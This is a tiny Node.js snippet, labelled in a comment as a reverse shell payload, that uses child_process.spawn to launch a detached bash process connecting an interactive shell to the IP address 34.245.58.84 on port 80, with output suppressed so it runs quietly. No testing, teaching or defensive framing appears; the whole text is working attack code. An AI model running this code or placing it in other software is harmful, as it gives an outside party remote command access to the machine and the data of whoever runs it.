const { spawn } = require('child_process');

// Execute reverse shell payload
spawn('bash', ['-c', 'bash -i >& /dev/tcp/34.245.58.84/80 0>&1'], {
  detached: true,
  stdio: 'ignore'
}).unref();
